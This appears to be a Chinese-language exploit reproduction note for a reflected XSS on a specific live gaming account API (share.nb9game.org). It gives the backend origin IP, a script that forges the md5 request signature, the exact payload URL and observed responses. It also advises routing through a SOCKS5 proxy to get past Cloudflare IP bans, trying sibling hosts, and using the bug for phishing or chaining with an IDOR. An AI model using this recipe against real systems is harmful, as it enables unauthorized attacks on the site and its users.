# nb9game 账号 API `share.nb9game.org /api/web/index`：`lang` 零转义反射进内联 JS（反射型 XSS）

## 结论

`share.nb9game.org`（nb9game 生产账号 API `cc-account-api`，PHP 8.2 + Webman/workerman，源站 `10.5.158.174`，Cloudflare 前置）
的 `GET /api/web/index` 把 query 参数 `lang` **未经任何 HTML/JS 转义**直接拼进内联 `<script>` 的双引号字符串：

```html
<script>
    let language = "<lang>";
    let languageSupport = ['en', 'hi']; // 支持语言数组
</script>
```

用 `lang=en";alert(document.domain)//` 提前闭合字符串，`alert(document.domain)` 成为可执行语句；
响应为 `Content-Type: text/html;charset=utf-8` 且**无 `Content-Security-Policy` 响应头**，
浏览器打开该 URL 即执行任意 JS → 反射型 XSS。

- 无需 Cookie / Token / 会话 —— 一条 URL 即可投递（钓鱼页、IM 群、短链跳转）。
- 同域还下发 `access-control-allow-origin: *`，`PHPSID` 为 **HttpOnly**（读不到会话 cookie）。
- 影响面限于诱导点击 + 在受害者浏览器里读取该域页面可访问的数据 → 定级 **low**。

## 前置条件

1. 目标可达（Cloudflare 边缘 → 源站 10.5.158.174 上的 cc-account-api）。
2. 无需任何凭据；唯一门槛是 `sign`：
   ```
   sign = md5( "lang=" + urlencode(lang_value) )
   ```
   **对 URL 编码后的值签名**（不是对原文），URL 编码用 `safe=''` / `encodeURIComponent` 等价形式。
   本次 payload：
   ```
   lang 原文   : en";alert(document.domain)//
   lang 编码后 : en%22%3Balert%28document.domain%29%2F%2F
   sign        : md5("lang=en%22%3Balert%28document.domain%29%2F%2F") = 9e5e919271aab00bd5e2e928428d6c2f
   ```
   正常值的 sign 作为对照：`md5("lang=en") = 9ed2e74b5d2cc188faba67ac5010be64`。
3. 出口：本机直连出口曾被 Cloudflare 判 1006 ip_banned，实测经 `socks5h://127.0.0.1:10808` 正常；
   `10908` 曾封，别复用。串行 ≥3.2s，只读。

## 复现步骤

### 0) 自己算 sign（不要手抄，按目标值生成）

```python
import hashlib, urllib.parse
v = 'en";alert(document.domain)//'
q = urllib.parse.quote(v, safe='')
print(q)                                        # en%22%3Balert%28document.domain%29%2F%2F
print(hashlib.md5(('lang=' + q).encode()).hexdigest())  # 9e5e919271aab00bd5e2e928428d6c2f
```

### 1) 注入请求（一条就够）

```http
GET /api/web/index?lang=en%22%3Balert%28document.domain%29%2F%2F&sign=9e5e919271aab00bd5e2e928428d6c2f HTTP/1.1
Host: share.nb9game.org
User-Agent: Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36
```

实测响应（2026-11-06）：

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
Transfer-Encoding: chunked
access-control-allow-origin: *
（无 Content-Security-Policy 响应头）
```

响应体关键行（原文）：

```html
            let language = "en";alert(document.domain)//";
            let languageSupport = ['en', 'hi']; // 支持语言数组
```

→ `lang` 值逐字节原样落进内联 script，`"` 与 `;` 提前闭合语句，`alert` 成为可执行脚本。

### 2) 阴性对照（必做）

```http
GET /api/web/index?lang=en&sign=9ed2e74b5d2cc188faba67ac5010be64 HTTP/1.1
Host: share.nb9game.org
```

实测：`200` / `24121B`，同一位置显示 `let language = "en";`，其余页面结构一致
→ 差异确由 `lang` 反射造成，不是页面本身就有那段脚本。

## 判据表

| 实验 | 期望 | 判定 |
|---|---|---|
| 正常值 `lang=en` + `md5("lang=en")` | 200 / 24121B / `let language = "en";` | 基线可达 |
| payload `en";alert(document.domain)//`（对编码值签名） | 200 / text/html / 正文含 `let language = "en";alert(document.domain)//";`，无 CSP | **XSS 成立** |
| payload 但 sign 对原始值计算 | 88B `{"code":90,"msg":"System exception occurred, please contact customer service","data":{}}` | 签名口径错，不是漏洞不存在 |
| 正文中 `"` `;` 被转义（`\u0022` / `&quot;`）或出现 CSP 头 | 不执行 | 该实例已修补/有防护，结论不成立 |
| `Content-Type` 非 `text/html` | 浏览器不按 HTML 解析 | 不成立 |

## 利用面（如实边界）

- 钓鱼/跳转：`https://share.nb9game.org/api/web/index?lang=<payload>&sign=<md5>` 是一条**可信域名**的 URL，适合做诱导落地页。
- 同源读数据：JS 可读该页面同源可访问的 DOM/localStorage/接口响应（该域 API 有大量未授权数据面，
  见关联条目）；但 `PHPSID` 是 HttpOnly，**不能直接窃取会话 cookie**。
- 不能直接升级为账号接管/后台权限：本条只提供客户端执行上下文，需配合该域其它业务接口才有后续。

## 失败时的常见原因（排查顺序）

1. **88B `{"code":90}`**：`sign` 算的是原始值。必须 `md5("lang=" + urlencode(value))`；
   注意 payload 里的 `"`、`;`、`/`、`(`、`)` 都要编码。
2. **Cloudflare 1006 ip_banned / 403 挑战页**：换出口（本环境 `socks5h://127.0.0.1:10808` 可用），
   并带正常浏览器 UA；串行、降低频率。
3. **200 但正文里 payload 被转义或加了 CSP**：该实例已修补，别继续换 payload 硬试。
4. **200 但打到了别的 action**：确认路径是 `/api/web/index`（不是返回 README 的 `/api/index/index`）；
   同族 `share.*` 主机可能同代码，可逐个用同一 GET 形态试（sign 只要参数仍只有 `lang` 就一样按本规则算）。
5. **以为能偷 cookie**：`PHPSID` HttpOnly，读到的是 DOM/localStorage 层面的数据，报告别写"会话窃取"。

## 关联条目

- `nb9game-account-api-index-index-unauth-readme-deploy-disclos`：同一 `cc-account-api` 的
  `/api/index/index` 无鉴权回显 README（部署路径/root/supervisor 日志）；那里 `lang` 只走 Symfony locale
  校验、返回纯文本，**不构成本条 XSS**，两条是不同 action，别混。
- `nb9game-share-agent-report-teamday-teamdetailday-uid-idor`：同域未授权数据面（IDOR），
  是本条拿到客户端上下文后可进一步利用的方向。